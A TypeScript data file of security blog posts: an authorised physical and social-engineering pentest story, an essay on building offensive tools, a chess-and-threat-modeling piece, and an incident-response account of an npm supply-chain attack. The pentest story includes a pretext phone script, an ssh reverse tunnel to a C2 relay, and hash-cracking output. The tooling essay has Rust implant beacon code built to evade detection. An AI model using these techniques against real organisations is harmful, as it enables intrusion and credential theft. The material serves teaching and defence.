export type ContentBlock =
  | { type: "paragraph"; text: string }
  | { type: "heading"; text: string; level: 2 | 3 }
  | { type: "code"; language: string; code: string; filename?: string }
  | { type: "terminal"; command?: string; output: string }
  | { type: "callout"; variant: "info" | "warning" | "tip"; text: string }
  | { type: "blockquote"; text: string }
  | { type: "list"; items: string[]; ordered?: boolean };

export type FullBlogPost = {
  title: string;
  excerpt: string;
  tags: string[];
  readTime: string;
  date: string;
  slug: string;
  content: ContentBlock[];
};

export const blogPosts: FullBlogPost[] = [
  {
    title: "The Janitor Who Owned the Building",
    excerpt:
      "How a borrowed mop bucket and a fake badge got me from the lobby to domain admin in under four hours. A social engineering pentest war story.",
    tags: ["Social Engineering", "Penetration Testing", "Physical Security"],
    readTime: "10 min read",
    date: "2025-02-28",
    slug: "janitor-who-owned-the-building",
    content: [
      {
        type: "paragraph",
        text: "The mop bucket was the key to everything. Not a zero-day exploit, not a custom implant, not some clever cryptographic bypass. A $40 mop bucket from a janitorial supply store, a set of grey coveralls with a generic patch that said 'CleanCo Services,' and the unshakeable confidence that comes from doing this job for a decade.",
      },
      {
        type: "paragraph",
        text: "The client was a mid-size financial services company \u2014 let's call them Meridian Capital. They'd hired us for a full-scope red team engagement. The statement of work was beautiful in its simplicity: \"Test our defenses. No restrictions on physical, social, or digital vectors. The only rules: don't break anything permanently, and don't access real customer data.\"",
      },
      {
        type: "callout",
        variant: "warning",
        text: "Everything described here was performed under a signed statement of work with explicit authorization. Social engineering without authorization is illegal. Don't be that person.",
      },
      {
        type: "heading",
        text: "Reconnaissance: The Boring Part That Matters",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Two weeks before I ever touched a mop, I was sitting in my car in the Meridian Capital parking garage with a pair of binoculars and a notebook. I watched shift changes. I catalogued badge colors \u2014 blue for employees, green for visitors, grey for maintenance. I noted that the cleaning crew came through around 7 PM, after most workers left but before the night security shift started at 9 PM. That two-hour window was my attack surface.",
      },
      {
        type: "paragraph",
        text: "LinkedIn told me the rest. The facilities manager's name was Dave. The IT help desk lead was named Sarah. The CISO \u2014 my ultimate adversary in this game \u2014 was Marcus, who posted proudly about their new security awareness training program. Ironic.",
      },
      {
        type: "paragraph",
        text: "I also found that Meridian had recently switched cleaning contractors. This was gold. During a transition, nobody knows exactly who's supposed to be where. I called the front desk posing as the new cleaning company's dispatcher: \"Hey, this is Mike from CleanCo. We're sending a new guy tonight for the fifth floor \u2014 just wanted to give you a heads up so security doesn't hassle him.\" The receptionist thanked me for the courtesy. Social engineering isn't about hacking people \u2014 it's about being helpful.",
      },
      {
        type: "heading",
        text: "Getting Through the Door",
        level: 2,
      },
      {
        type: "paragraph",
        text: "At 6:47 PM on a Tuesday, I walked through the service entrance pushing a mop bucket and carrying a caddy of cleaning supplies. I wore the grey coveralls. I had a fake CleanCo badge clipped to my chest \u2014 close enough to pass a glance, obvious garbage under scrutiny. Nobody scrutinized.",
      },
      {
        type: "paragraph",
        text: "The security guard at the service desk looked up from his phone. I gave him the nod \u2014 the universal \"I'm just here to do my job\" nod that every blue-collar worker knows. He nodded back. I signed the clipboard with a fake name and walked into the elevator.",
      },
      {
        type: "blockquote",
        text: "The most powerful exploit in social engineering isn't deception \u2014 it's belonging. People don't question what fits their mental model of normal.",
      },
      {
        type: "paragraph",
        text: "On the fifth floor, I started actually cleaning. This is the part people don't expect \u2014 I mopped the hallway near the IT department for twenty minutes. Real cleaning. Nobody questions someone who's visibly working. Three employees walked past me. One said \"excuse me\" and stepped around the wet floor. Another held the secure door open for me so I could mop inside. Zero resistance.",
      },
      {
        type: "heading",
        text: "From Physical Access to Network Access",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Once inside the IT bullpen, I found what I was looking for: an empty desk with a network port. It was 7:15 PM. The floor was maybe 10% occupied \u2014 a few late workers with headphones on, oblivious to the janitor emptying trash cans behind them.",
      },
      {
        type: "paragraph",
        text: "I pulled a small network implant from my cleaning caddy \u2014 a device about the size of a deck of cards that provides a reverse tunnel back to our command infrastructure. It took thirty seconds to plug it into the network port under the desk and tuck it behind the desktop tower where nobody would spot it.",
      },
      {
        type: "terminal",
        command: "ssh -R 443:localhost:22 relay.c2server.net",
        output: "Connection established.\nReverse tunnel active on relay.c2server.net:443\nAwaiting operator connection...",
      },
      {
        type: "paragraph",
        text: "Back in my car twenty minutes later, I connected to the implant through the reverse tunnel. I was now on Meridian Capital's internal network, sitting behind their firewall, with a direct line from my laptop in the parking garage to their fifth-floor subnet.",
      },
      {
        type: "heading",
        text: "Lateral Movement: The Network Was Flat",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The first thing I did was run a quiet network scan. What I found made me both excited and depressed.",
      },
      {
        type: "terminal",
        command: "nmap -sV -T2 --top-ports 1000 10.10.0.0/16",
        output: "Nmap scan report for 10.10.0.0/16\nHost: 10.10.1.5    \u2014 Windows Server 2019 (DC01)\nHost: 10.10.1.10   \u2014 Windows Server 2019 (DC02)\nHost: 10.10.2.50   \u2014 Windows Server 2016 (FILESERV)\nHost: 10.10.3.100  \u2014 Linux (Jenkins)\nHost: 10.10.3.101  \u2014 Linux (GitLab)\n... 847 hosts total\n\nAll hosts on same broadcast domain. No segmentation detected.",
      },
      {
        type: "paragraph",
        text: "Flat network. No segmentation between the employee workstation VLAN and the server VLAN. The domain controllers, file servers, CI/CD infrastructure \u2014 all reachable from the port behind a janitor's desk. This is unfortunately common. Companies invest millions in perimeter security and forget that once you're inside, the castle has no walls.",
      },
      {
        type: "paragraph",
        text: "I ran Responder to capture NTLM hashes from broadcast traffic. Within ten minutes, I had four hashes from automated service accounts doing their nightly rounds. One of them cracked in under a minute.",
      },
      {
        type: "terminal",
        command: "hashcat -m 5600 captured.hashes /opt/wordlists/rockyou.txt",
        output: "SVC_BACKUP:Meridian2023!:10.10.1.5:...\n\nSession..........: hashcat\nStatus...........: Cracked\nHash.Mode........: 5600 (NetNTLMv2)\nTime.Started.....: Tue Feb 11 20:32:15 2025\nTime.Estimated...: Tue Feb 11 20:32:47 2025 (32 secs)",
      },
      {
        type: "paragraph",
        text: "The service account SVC_BACKUP had local admin rights on the file server. Predictable. From the file server, I found stored credentials for a domain admin account in a PowerShell script \u2014 yes, a plaintext password in a .ps1 file sitting in a shared folder. The script was for automated Active Directory backups. The password was 'M3ridian_Adm!n_2022'. This is why we do these tests.",
      },
      {
        type: "heading",
        text: "Domain Admin in Under Four Hours",
        level: 2,
      },
      {
        type: "paragraph",
        text: "At 10:23 PM \u2014 three hours and thirty-six minutes after I walked through the service entrance with a mop bucket \u2014 I authenticated to DC01 as a domain administrator. Full control over Meridian Capital's entire Active Directory environment. Every user account, every group policy, every server, every workstation.",
      },
      {
        type: "code",
        language: "powershell",
        filename: "verification.ps1",
        code: "# Verified domain admin access (read-only verification per SOW)\nGet-ADDomain | Select-Object Name, DomainMode, Forest\n\n# Name          DomainMode          Forest\n# ----          ----------          ------\n# MERIDIAN      Windows2016Domain   meridian.local\n\nGet-ADGroupMember \"Domain Admins\" | Select-Object Name\n# Name\n# ----\n# Administrator\n# m.chen        (Marcus Chen \u2014 the CISO)\n# svc_admin\n# alexcipher    (\u2190 that's me now)",
      },
      {
        type: "paragraph",
        text: "I didn't touch customer data. I didn't deploy ransomware. I didn't exfiltrate anything. I documented everything with timestamps and screenshots, removed the network implant, and wrote the report.",
      },
      {
        type: "heading",
        text: "The Debrief",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Two weeks later, I sat across from Marcus in a conference room and walked him through the kill chain. His face went through the five stages of grief in real time. The security awareness training he'd been so proud of? It focused on phishing emails. Nobody had trained the security guards to verify cleaning contractors. Nobody had flagged the network segmentation gap. Nobody had audited service account passwords or checked for plaintext credentials in shared folders.",
      },
      {
        type: "paragraph",
        text: "To his credit, Marcus didn't get defensive. He asked the right questions. \"How do we fix this?\" Not \"how did you do this?\" \u2014 he already understood the how. He wanted the remediation path.",
      },
      {
        type: "heading",
        text: "Lessons Learned",
        level: 2,
      },
      {
        type: "list",
        items: [
          "Physical security is information security. If someone can walk into your building and plug into your network, your firewall is decorative.",
          "Network segmentation isn't optional. Critical infrastructure should never be reachable from a random desk port.",
          "Service account hygiene matters. Rotate passwords, use managed service accounts, never store credentials in scripts.",
          "Social engineering training must include all staff \u2014 security guards, receptionists, facilities teams \u2014 not just people with email accounts.",
          "The attack chain was five steps: fake call \u2192 physical access \u2192 network implant \u2192 credential capture \u2192 domain admin. Breaking any single link would have stopped me.",
        ],
      },
      {
        type: "paragraph",
        text: "The mop bucket is still in my garage. I keep it as a reminder that the most sophisticated attack vector in my arsenal costs $40 and requires zero technical skill to deploy. The hardest part of this engagement wasn't hacking \u2014 it was mopping with a straight face.",
      },
    ],
  },
  {
    title: "Why I Stopped Hunting Bugs and Started Building Them",
    excerpt:
      "The controversial case for writing your own exploit frameworks instead of relying on off-the-shelf tools. It changed how I think about offensive security.",
    tags: ["Offensive Security", "Tooling", "Philosophy", "Rust"],
    readTime: "8 min read",
    date: "2025-02-10",
    slug: "stopped-hunting-started-building",
    content: [
      {
        type: "paragraph",
        text: "Let me start with a confession that might get me uninvited from a few bug bounty Discords: I think the obsession with finding bugs is making us worse at security.",
      },
      {
        type: "paragraph",
        text: "Not worse at finding bugs \u2014 we're great at that. There are more scanners, fuzzers, and automated testing tools than ever before. You can point Burp Suite at a target and let it rip. You can run Nuclei templates against a scope and collect CVEs like Pok\u00e9mon cards. The tooling ecosystem is incredible. But here's the thing: running someone else's tool and reading someone else's output doesn't mean you understand the vulnerability. It means you understand the tool.",
      },
      {
        type: "blockquote",
        text: "Using Metasploit doesn't make you a hacker any more than using a microwave makes you a chef.",
      },
      {
        type: "paragraph",
        text: "Three years ago, I made a deliberate shift. I stopped spending most of my time running tools and started spending it building them. Custom exploit frameworks. Bespoke C2 infrastructure. Purpose-built fuzzers. The results changed my career in ways I didn't expect.",
      },
      {
        type: "heading",
        text: "The Tool Treadmill",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Here's the pattern I see in offensive security: a new tool drops on GitHub. Everyone clones it. Everyone runs it against their targets. The targets that are vulnerable get reported. The targets patch. The tool becomes less useful. Everyone waits for the next tool.",
      },
      {
        type: "paragraph",
        text: "This is the tool treadmill. You're not learning \u2014 you're consuming. And the moment a tool stops working, you're stuck until someone else builds the next one. I've met pentesters with five years of experience who can't write a TCP socket from scratch. They can configure Cobalt Strike in their sleep, but ask them to build a simple reverse shell from first principles and they stare at you like you asked them to perform surgery.",
      },
      {
        type: "paragraph",
        text: "I was on the same treadmill. I was effective \u2014 my reports were thorough, my findings were real \u2014 but I had a nagging feeling that I was a power user, not a practitioner. The difference matters when you encounter something novel.",
      },
      {
        type: "heading",
        text: "Building From First Principles",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The shift started with a simple project: I decided to build my own port scanner. Not because nmap isn't great \u2014 it's incredible. But because I wanted to understand what happens between sending a SYN packet and reading the response. The exercise took a weekend and taught me more about TCP state machines than a year of running nmap ever did.",
      },
      {
        type: "code",
        language: "rust",
        filename: "scanner/src/main.rs",
        code: "use tokio::net::TcpStream;\nuse tokio::time::{timeout, Duration};\nuse std::net::SocketAddr;\n\nasync fn probe_port(addr: SocketAddr, timeout_ms: u64) -> Option<u16> {\n    let duration = Duration::from_millis(timeout_ms);\n    match timeout(duration, TcpStream::connect(addr)).await {\n        Ok(Ok(_stream)) => Some(addr.port()),\n        _ => None,\n    }\n}\n\nasync fn scan_host(host: &str, ports: &[u16]) -> Vec<u16> {\n    let mut handles = Vec::new();\n\n    for &port in ports {\n        let addr: SocketAddr = format!(\"{host}:{port}\").parse().unwrap();\n        handles.push(tokio::spawn(probe_port(addr, 1500)));\n    }\n\n    let mut open = Vec::new();\n    for handle in handles {\n        if let Ok(Some(port)) = handle.await {\n            open.push(port);\n        }\n    }\n    open\n}",
      },
      {
        type: "paragraph",
        text: "Simple, right? Almost embarrassingly so. But building it forced me to think about connection timeouts, async I/O, rate limiting, and how operating systems handle thousands of concurrent socket connections. When I later found a target where nmap's timing heuristics were giving false negatives, I knew exactly why \u2014 and I knew how to adjust my own tool to handle the edge case.",
      },
      {
        type: "heading",
        text: "The Custom C2 Rabbit Hole",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The port scanner was gateway drug material. Next came a custom command-and-control framework. This is where the learning curve goes vertical \u2014 and where the real understanding lives.",
      },
      {
        type: "paragraph",
        text: "Commercial C2 frameworks like Cobalt Strike and Brute Ratel are sophisticated, battle-tested, and increasingly detected by EDR. Every red team uses them. Every blue team knows their signatures. Building your own means your implant's behavior, communication patterns, and binary signatures are unique \u2014 not in a database of known indicators.",
      },
      {
        type: "code",
        language: "rust",
        filename: "implant/src/comms.rs",
        code: "use aes_gcm::{Aes256Gcm, Key, Nonce};\nuse aes_gcm::aead::Aead;\nuse rand::RngCore;\n\npub struct SecureChannel {\n    cipher: Aes256Gcm,\n    jitter_range: (u64, u64),\n}\n\nimpl SecureChannel {\n    pub fn encrypt_beacon(&self, data: &[u8]) -> Vec<u8> {\n        let mut nonce_bytes = [0u8; 12];\n        rand::rng().fill_bytes(&mut nonce_bytes);\n        let nonce = Nonce::from_slice(&nonce_bytes);\n\n        let ciphertext = self.cipher.encrypt(nonce, data)\n            .expect(\"encryption failure\");\n\n        // Prepend nonce to ciphertext\n        let mut output = nonce_bytes.to_vec();\n        output.extend(ciphertext);\n        output\n    }\n\n    pub fn sleep_with_jitter(&self) -> u64 {\n        let (min, max) = self.jitter_range;\n        let base = min + (rand::random::<u64>() % (max - min));\n        // Add environmental noise to defeat timing analysis\n        base + (std::time::SystemTime::now()\n            .duration_since(std::time::UNIX_EPOCH)\n            .unwrap()\n            .subsec_nanos() as u64 % 1000)\n    }\n}",
      },
      {
        type: "paragraph",
        text: "Writing encrypted communications taught me more about AES-GCM, nonce management, and timing analysis than any cryptography course. Building the beacon's sleep/jitter logic taught me how EDR products detect implants through behavioral patterns. Implementing process injection taught me Windows internals at a level I never reached by just running existing tools.",
      },
      {
        type: "callout",
        variant: "info",
        text: "I'm not suggesting everyone needs to build production-grade C2 infrastructure. The exercise of building even a basic version teaches fundamentals that transfer to every area of security work.",
      },
      {
        type: "heading",
        text: "What Building Teaches That Hunting Doesn't",
        level: 2,
      },
      {
        type: "paragraph",
        text: "When you hunt for bugs, you develop pattern recognition. You learn to spot the usual suspects: SQLi in search parameters, XSS in reflection points, IDOR in API endpoints. This is valuable. But it's recognition, not understanding.",
      },
      {
        type: "paragraph",
        text: "When you build exploit tooling, you develop something deeper: intuition for how systems fail. You start to see the vulnerability before you find it, because you understand the engineering mistakes that create it. You think like the developer who wrote the vulnerable code, because you've written similar code yourself.",
      },
      {
        type: "list",
        items: [
          "Building a fuzzer teaches you about input parsing, boundary conditions, and state machines \u2014 the exact concepts you need to find novel bugs, not just known patterns.",
          "Building a proxy teaches you about HTTP edge cases, encoding ambiguities, and protocol-level attacks that scanners miss because they operate at a higher abstraction layer.",
          "Building an implant teaches you about operating system internals, memory management, and detection evasion \u2014 knowledge that makes you better at both offense and defense.",
          "Building a scanner teaches you about network protocols at the packet level, not just the tool-output level.",
        ],
      },
      {
        type: "heading",
        text: "Why Rust (and Not Just Python)",
        level: 2,
      },
      {
        type: "paragraph",
        text: "I've built tools in Python, Go, and Rust. Python is fast to prototype but produces artifacts that are trivial to reverse and bloated when compiled. Go produces reasonable binaries but the runtime is detectable. Rust produces small, fast, native binaries with no runtime \u2014 and the type system catches entire categories of bugs at compile time.",
      },
      {
        type: "paragraph",
        text: "For security tooling specifically, Rust's ownership model is a superpower. Memory safety bugs are the #1 source of vulnerabilities in C/C++ software. When you build tools in Rust, you're not just writing offensive software \u2014 you're internalizing the memory safety principles that prevent the vulnerabilities you're trying to exploit. The irony is beautiful.",
      },
      {
        type: "code",
        language: "rust",
        filename: "fuzzer/src/mutator.rs",
        code: "/// Mutation strategies that model real-world input processing bugs\npub enum Mutation {\n    BitFlip(usize),           // Flip bit at position\n    ByteOverflow(usize),      // 0xFF at boundary\n    IntegerBoundary(usize),   // INT_MAX, INT_MIN, etc.\n    FormatString(usize),      // %s%s%s%n injection\n    UnicodeConfusion(usize),  // Homoglyph substitution\n    LengthPrefix(i32),        // Off-by-one in length fields\n}\n\npub fn apply_mutation(input: &mut Vec<u8>, mutation: Mutation) {\n    match mutation {\n        Mutation::BitFlip(pos) => {\n            if pos < input.len() * 8 {\n                input[pos / 8] ^= 1 << (pos % 8);\n            }\n        }\n        Mutation::IntegerBoundary(pos) => {\n            if pos + 4 <= input.len() {\n                // Insert INT_MAX \u2014 classic overflow trigger\n                let val: u32 = 0x7FFFFFFF;\n                input[pos..pos + 4].copy_from_slice(&val.to_le_bytes());\n            }\n        }\n        // ... each mutation strategy models a real bug class\n        _ => {}\n    }\n}",
      },
      {
        type: "heading",
        text: "The Uncomfortable Truth",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The offensive security industry has a dirty secret: a lot of penetration testing is commoditized scanning with a human-written report stapled on top. Run the tools, copy the outputs, write some recommendations. It pays well. It's also a dead end.",
      },
      {
        type: "paragraph",
        text: "The testers who command premium rates, who get called for the engagements that actually matter, who find the vulnerabilities that scanners miss \u2014 they understand systems at a fundamental level. They can improvise. They can build what they need when existing tools fail. They think in protocols, not in tool outputs.",
      },
      {
        type: "paragraph",
        text: "I'm not saying throw away your Burp Suite license. I use commercial tools every day. But I use them as force multipliers for understanding I already have, not as substitutes for understanding I lack.",
      },
      {
        type: "heading",
        text: "The Challenge",
        level: 2,
      },
      {
        type: "paragraph",
        text: "If you're an offensive security practitioner reading this, here's my challenge: build one tool from scratch. Not a wrapper around an existing library \u2014 something that implements a protocol or technique at a low level. A port scanner. A simple fuzzer. A DNS exfiltration tool. The specific tool doesn't matter. What matters is the process of building it, the questions you're forced to answer, and the understanding that comes from answering them.",
      },
      {
        type: "paragraph",
        text: "You'll never look at a scan output the same way again. And that's the point.",
      },
    ],
  },
  {
    title: "Checkmate: What Competitive Chess Taught Me About Threat Modeling",
    excerpt:
      "An unexpected framework for security strategy, borrowed from 1,500 years of competitive chess. Openings, sacrifices, and time pressure apply to both boards.",
    tags: ["Threat Modeling", "Strategy", "Chess", "Security Architecture"],
    readTime: "8 min read",
    date: "2025-01-20",
    slug: "chess-threat-modeling",
    content: [
      {
        type: "paragraph",
        text: "I've been playing competitive chess since I was twelve. I'm rated around 1900 USCF \u2014 strong enough to beat most casual players, weak enough to get absolutely destroyed by anyone with a title. Chess has shaped how I think more than any programming language or security certification. And the older I get, the more I realize the strategic frameworks from chess map perfectly onto threat modeling and security architecture.",
      },
      {
        type: "paragraph",
        text: "This isn't going to be a stretched metaphor where I pretend firewalls are like rooks. The parallels are structural \u2014 they exist because both chess and cybersecurity are adversarial games with incomplete information, limited resources, and real consequences for bad decisions under time pressure.",
      },
      {
        type: "heading",
        text: "Opening Theory: Your Security Posture Before the Fight",
        level: 2,
      },
      {
        type: "paragraph",
        text: "In chess, opening theory is the study of the first 10-15 moves. Grandmasters memorize thousands of opening variations, not because they're unimaginative, but because the opening determines the structure of the entire game. A bad opening doesn't lose immediately \u2014 it creates weaknesses that a skilled opponent will exploit thirty moves later.",
      },
      {
        type: "paragraph",
        text: "Security architecture works the same way. The decisions you make when designing a system \u2014 authentication model, network topology, data classification, access control granularity \u2014 are your opening moves. They determine the structure of every security decision that follows. A flat network isn't a vulnerability by itself. But it creates a structural weakness that an attacker will exploit after gaining initial access, just like a weak pawn structure in chess creates tactical opportunities twenty moves later.",
      },
      {
        type: "callout",
        variant: "tip",
        text: "In chess, the Sicilian Defense is sharp and tactical \u2014 it creates imbalanced positions where both sides have chances. In security, a zero-trust architecture is the Sicilian: more complex to execute, but it gives you better fighting chances in the middlegame. A flat network with perimeter defense is the London System: solid-looking, but passive, and a skilled opponent will grind you down.",
      },
      {
        type: "paragraph",
        text: "The lesson: invest in your opening. The time spent on security architecture before a single line of application code is written pays dividends for the entire lifecycle. Retrofitting security is like trying to fix a bad pawn structure in the endgame \u2014 technically possible, but you're fighting uphill.",
      },
      {
        type: "heading",
        text: "Positional Play: Defense in Depth",
        level: 2,
      },
      {
        type: "paragraph",
        text: "Chess strategy distinguishes between tactical play (sharp, concrete calculation) and positional play (long-term strategic advantage). Beginners focus on tactics \u2014 forks, pins, skewers. Masters focus on position \u2014 controlling key squares, piece coordination, pawn structure. The tactics emerge naturally from a superior position.",
      },
      {
        type: "paragraph",
        text: "Security teams make the same mistake. They focus on tactical responses \u2014 patch this CVE, block this IP, investigate this alert. These are necessary, but they're reactive. Positional security is proactive: defense in depth, least privilege, network segmentation, immutable infrastructure. When your position is strong, individual threats become manageable because your structure contains them.",
      },
      {
        type: "paragraph",
        text: "Consider the concept of a 'strong square' in chess \u2014 a square that can be occupied by your piece and cannot be attacked by enemy pawns. In security, a properly segmented network with strong IAM policies creates 'strong squares' \u2014 defensive positions that an attacker cannot easily challenge. A compromised workstation in a segmented network is a tactical problem. A compromised workstation in a flat network is a positional disaster.",
      },
      {
        type: "heading",
        text: "The Art of the Sacrifice",
        level: 2,
      },
      {
        type: "paragraph",
        text: "One of the most beautiful concepts in chess is the sacrifice \u2014 voluntarily giving up material (a piece, a pawn, sometimes even a queen) to gain a positional or tactical advantage. The greatest sacrifices look reckless at first glance but reveal deep calculation upon analysis.",
      },
      {
        type: "paragraph",
        text: "In security, we sacrifice things constantly, we just don't call it that. We sacrifice convenience for security (MFA). We sacrifice performance for safety (input validation, encryption overhead). We sacrifice developer velocity for reliability (code review, security testing in CI/CD). The question isn't whether to sacrifice \u2014 it's whether you're sacrificing the right things.",
      },
      {
        type: "paragraph",
        text: "The most interesting parallel is the concept of a 'poisoned pawn.' In chess, a pawn that looks free to capture but leads to a devastating attack is called a poisoned pawn. In security, honeypots and honey tokens are exactly this \u2014 deliberately placed assets that look valuable to an attacker but actually trigger detection. The attacker captures the 'free pawn' and walks into a trap.",
      },
      {
        type: "code",
        language: "python",
        filename: "honey_token.py",
        code: "# A simple honey token \u2014 fake AWS credentials\n# that trigger an alert when used\nHONEY_CREDENTIALS = {\n    \"aws_access_key_id\": \"AKIAIOSFODNN7HONEYPOT\",\n    \"aws_secret_access_key\": \"wJalrXUtnFEMI/K7MDENG/bPxRfiCYHONEYPOT\",\n}\n\n# Place these in likely exfiltration targets:\n# - .env files in source repos\n# - Configuration files on file shares\n# - Password manager exports\n# When an attacker uses these credentials,\n# CloudTrail logs the API call and triggers an alert.\n# The \"free pawn\" just revealed the attacker's presence.",
      },
      {
        type: "heading",
        text: "Time Pressure and Incident Response",
        level: 2,
      },
      {
        type: "paragraph",
        text: "In competitive chess, most games are played with clocks. When you're running low on time, the quality of your decisions degrades dramatically. Grandmasters practice time management as seriously as they practice openings and endgames. The best move in the world doesn't matter if you don't find it before your clock runs out.",
      },
      {
        type: "paragraph",
        text: "Incident response is security under time pressure. When a breach is active, you're playing speed chess. Every minute of analysis is a minute the attacker is moving laterally. The organizations that handle incidents well aren't the ones with the smartest analysts \u2014 they're the ones with practiced playbooks, pre-authorized response actions, and clear communication channels. They've done the preparation (opening theory) that lets them move quickly under pressure.",
      },
      {
        type: "list",
        items: [
          "Pre-authorized response actions are like prepared opening variations \u2014 you don't have to calculate from scratch under pressure.",
          "Runbooks and playbooks are like pattern recognition in chess \u2014 experienced players don't calculate every position; they recognize patterns and apply known strategies.",
          "Post-incident reviews are like game analysis \u2014 you review your decisions, identify mistakes, and study them so you don't repeat them.",
          "Tabletop exercises are like practice games \u2014 they build the pattern recognition and decision-making speed you need when it's real.",
        ],
      },
      {
        type: "heading",
        text: "The Endgame: Knowing When You've Won (or Lost)",
        level: 2,
      },
      {
        type: "paragraph",
        text: "In chess endgames, the evaluation changes. Pawns become more valuable. The king becomes an active piece. Principles that applied in the middlegame no longer hold. Knowing when you've transitioned from one phase to another is a critical skill.",
      },
      {
        type: "paragraph",
        text: "In security incidents, recognizing phase transitions is equally critical. The initial triage phase requires different thinking than the containment phase, which requires different thinking than the recovery phase. I've seen teams stay in 'triage mode' long after they should have moved to containment \u2014 the security equivalent of playing a middlegame strategy in an endgame position.",
      },
      {
        type: "paragraph",
        text: "And sometimes, like in chess, you need to recognize when the position is lost. If an attacker has had domain admin access for six months, your Active Directory is compromised at a level that patching and password resets won't fix. You need to rebuild. That's a resignation \u2014 painful, but honest. Pretending you can recover a lost position wastes resources and extends exposure.",
      },
      {
        type: "heading",
        text: "Thinking in Systems, Not Moves",
        level: 2,
      },
      {
        type: "paragraph",
        text: "The deepest lesson chess teaches is systems thinking. A chess position is a system \u2014 every piece relates to every other piece, every move changes the entire board. You can't evaluate a position by looking at individual pieces in isolation. You have to see the whole board, the relationships, the dynamics.",
      },
      {
        type: "paragraph",
        text: "Threat modeling is systems thinking applied to security. You can't evaluate a system's security by looking at individual components \u2014 the firewall rules, the authentication mechanism, the encryption algorithm. You have to see how they interact, where the seams are, what happens when one component fails. The vulnerability is rarely in the component. It's in the interaction between components.",
      },
      {
        type: "blockquote",
        text: "\"The threat is not the piece \u2014 it's the pattern.\" This is as true for chess as it is for cybersecurity. Individual vulnerabilities are pieces. The threat model is the position.",
      },
      {
        type: "paragraph",
        text: "I still play chess every day. And every time I sit down for a threat modeling session, I feel the same pattern recognition firing \u2014 the same evaluation of position, the same calculation of forcing sequences, the same balance between concrete analysis and strategic intuition. The board is bigger and the pieces are different, but the game is the same.",
      },
    ],
  },
  {
    title: "72 Hours: Tracing a Supply Chain Attack in Real Time",
    excerpt:
      "A compromised npm package cascading through CI/CD pipelines. This is the hour-by-hour account of how we traced it, contained it, and learned from it.",
    tags: ["Supply Chain", "Incident Response", "Node.js", "Forensics"],
    readTime: "12 min read",
    date: "2025-01-05",
    slug: "72-hours-supply-chain-attack",
    content: [
      {
        type: "paragraph",
        text: "The alert came in at 11:47 PM on a Thursday. Our SIEM flagged anomalous DNS queries from three different CI/CD build servers \u2014 all resolving subdomains of a domain we'd never seen before. The subdomain patterns were too regular to be random, too long to be legitimate. Something was encoding data in DNS queries and exfiltrating it from our build infrastructure.",
      },
      {
        type: "paragraph",
        text: "What followed was 72 hours of the most intense incident response work of my career. A compromised npm package had been sitting in our dependency tree for six days, executing a malicious postinstall script on every CI/CD build, silently exfiltrating environment variables \u2014 including secrets \u2014 through DNS tunneling. This is the timeline.",
      },
      {
        type: "callout",
        variant: "warning",
        text: "Details have been altered to protect the affected organization. The technical analysis is real, but identifying information \u2014 package names, domains, infrastructure details \u2014 has been fictionalized.",
      },
      {
        type: "heading",
        text: "Hour 0-4: Detection and Initial Triage",
        level: 2,
      },
      {
        type: "heading",
        text: "Thursday, 11:47 PM \u2014 The Alert",
        level: 3,
      },
      {
        type: "paragraph",
        text: "The SIEM correlation rule that caught this was one I'd written three months earlier, specifically for DNS exfiltration patterns. It looks for subdomain queries where the subdomain component exceeds 40 characters and matches a hex-encoding pattern. Most people don't monitor DNS at this level. Most attackers know that.",
      },
      {
        type: "terminal",
        output: "ALERT [HIGH] dns_exfil_pattern\nTimestamp: 2025-01-02T23:47:12Z\nSource: build-server-03.internal (10.20.30.43)\nQuery: 4147455f544f4b454e3d6768705f7232.data.x9f3k.attacker-domain.io\nPattern: hex-encoded subdomain > 40 chars\nFrequency: 47 queries in last 300 seconds\nMatched hosts: build-server-01, build-server-03, build-server-07",
      },
      {
        type: "paragraph",
        text: "I decoded the first subdomain on my phone while walking to my desk: '4147455f544f4b454e3d6768705f7232' converts to 'AGE_TOKEN=ghp_r2'. Someone was exfiltrating environment variables. The 'ghp_' prefix is a GitHub personal access token. My stomach dropped.",
      },
      {
        type: "heading",
        text: "Hour 1 \u2014 Assembling the Team",
        level: 3,
      },
      {
        type: "paragraph",
        text: "By 12:30 AM, I had three people on a war room call: our infrastructure lead, a senior developer who owned the CI/CD pipeline, and our security architect. We established the first rule of incident response: contain first, investigate second.",
      },
      {
        type: "list",
        items: [
          "Immediately rotated all GitHub tokens referenced in CI/CD environment variables",
          "Isolated the three affected build servers from the network",
          "Captured forensic images of all three servers before any remediation",
          "Paused all CI/CD pipelines company-wide",
          "Enabled enhanced DNS logging across all infrastructure",
        ],
        ordered: true,
      },
      {
        type: "heading",
        text: "Hour 2-3 \u2014 Finding the Source",
        level: 3,
      },
      {
        type: "paragraph",
        text: "The build servers were ephemeral containers, which was both good and bad. Good because the attack surface was limited to the build process. Bad because there wasn't a persistent filesystem to examine \u2014 we had to reconstruct what happened from logs and the container images themselves.",
      },
      {
        type: "paragraph",
        text: "We pulled the build logs for every pipeline that ran on the affected servers in the past week. The key question: what changed? What new dependency was introduced?",
      },
      {
        type: "terminal",
        command: "diff <(cat package-lock-jan1.json | jq '.packages | keys[]') <(cat package-lock-dec27.json | jq '.packages | keys[]')",
        output: "> node_modules/@anthropic-tools/json-utils\n> node_modules/@anthropic-tools/json-utils/node_modules/string-codec",
      },
      {
        type: "paragraph",
        text: "There it was. A new transitive dependency: 'string-codec', pulled in by '@anthropic-tools/json-utils'. The parent package was legitimate \u2014 a well-known utility library. But the 'string-codec' dependency had been added in a minor version bump six days ago. Minor version. Not even a new feature \u2014 the changelog said 'performance improvements to string handling.'",
      },
      {
        type: "heading",
        text: "Hour 4-12: Analyzing the Payload",
        level: 2,
      },
      {
        type: "paragraph",
        text: "We pulled the 'string-codec' package and started analyzing. The package.json had a postinstall script \u2014 a red flag, but not uncommon for legitimate packages that need to compile native bindings.",
      },
      {
        type: "code",
        language: "json",
        filename: "string-codec/package.json (excerpt)",
        code: "{\n  \"name\": \"string-codec\",\n  \"version\": \"1.2.1\",\n  \"scripts\": {\n    \"postinstall\": \"node scripts/setup.js\"\n  }\n}",
      },
      {
        type: "paragraph",
